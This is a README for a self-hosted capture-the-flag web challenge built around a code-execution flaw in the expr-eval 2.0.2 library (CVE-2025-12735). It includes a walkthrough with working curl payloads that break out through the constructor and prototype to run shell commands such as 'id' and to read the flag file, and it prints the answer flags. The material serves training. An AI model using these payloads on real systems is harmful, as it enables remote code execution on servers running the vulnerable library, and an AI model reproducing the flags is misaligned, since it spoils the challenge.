# ⚡ TryHackJoe CTF Challenge

> **Category:** Web Exploitation  
> **Difficulty:** Medium 
> **CVE:** CVE-2025-12735
> **Flag:** `AISEC{w4kh4_3rgt1_chwiya_wlkn_tb4rklah_3lik}`

---

## 🗂️ Architecture Overview

```
┌─────────────────────────────────────────────────────────────┐
│                        Docker Network (ctf-net)             │
│                                                             │
│  ┌──────────────────────────┐   ┌────────────────────────┐  │
│  │  tryhackjoe-platform     │   │   react2shell-lab      │  │
│  │  (port 3000)             │   │   (port 4000)          │  │
│  │                          │   │                        │  │
│  │  ► Express app           │   │  ► React2Shell         │  │
│  │  ► expr-eval 2.0.2 ⚠️    │   │                        │  │
│  │  ► /api/calculate        │   │                        │  │
│  │  ► FLAG IS HERE ✅       │   │                        │  │
│  └──────────────────────────┘   └────────────────────────┘  │
│                                                             │
│  ┌──────────────────────────┐                               │
│  │  flag-vol (Docker vol)   │                               │
│  │  /home/joe/.secret/      │                               │
│  │  .flag.txt               │                               │
│  └──────────────────────────┘                               │
└─────────────────────────────────────────────────────────────┘
```

---

## 🚀 Deployment

```bash
# Build and start everything
docker-compose up --build

# Platform:  http://localhost:3000
# Lab:       http://localhost:4000
```

---


## 🧪 Exploitation

### Step 1 — Reconnaissance
```bash
# Check what libraries the platform exposes
curl http://localhost:3000/api/info
# Returns:
{
  "platform": "TryHackJoe",
  "version": "1.0.0",
  "dependencies": {
    "bcryptjs": "^2.4.3",
    "cookie-parser": "^1.4.6",
    "express": "^4.18.2",
    "express-session": "^1.17.3",
    "jsonwebtoken": "^9.0.2",
    "expr-eval": "2.0.2",
    "nunjucks": "^3.2.4",
    "sqlite3": "^5.1.7",
    "uuid": "^9.0.0"
  }
}
```

### Step 2 — CVE-2025-12735: Arbitrary Code Execution via context object manipulation in expr-eval
```bash
curl -X POST http://127.0.0.1:3000/api/calculate \
-H "Content-Type: application/json" \
-d '{"expr":"o = constructor; o.assign(__proto__, o.getOwnPropertyDescriptor(o.getPrototypeOf(toString), \"constructor\")); f = value(\"return global.process.mainModule.constructor._load('\''child_process'\'').execSync('\''id'\'').toString()\"); f()"}'

# Returns: {"result":"uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)\n"}
```

### Step 3 — Get the flag
```bash
curl -X POST http://127.0.0.1:3000/api/calculate \
-H "Content-Type: application/json" \
-d '{"expr":"o = constructor; o.assign(__proto__, o.getOwnPropertyDescriptor(o.getPrototypeOf(toString), \"constructor\")); f = value(\"return global.process.mainModule.constructor._load('\''child_process'\'').execSync('\''cat /home/joe/.secret/.flag.txt'\'').toString()\"); f()"}'

# Returns: {"result":"AISEC{w4kh4_3rgt1_chwiya_wlkn_tb4rklah_3lik}\n"}
```


### The lab was just a rabbit hole SORRY
Submit `THJ{3xpr_3v4l_RCE_1s_r3al_4nd_y0u_f0und_1t}` in the platform's Question 5 input.

---

*Built by J0eHarr7*
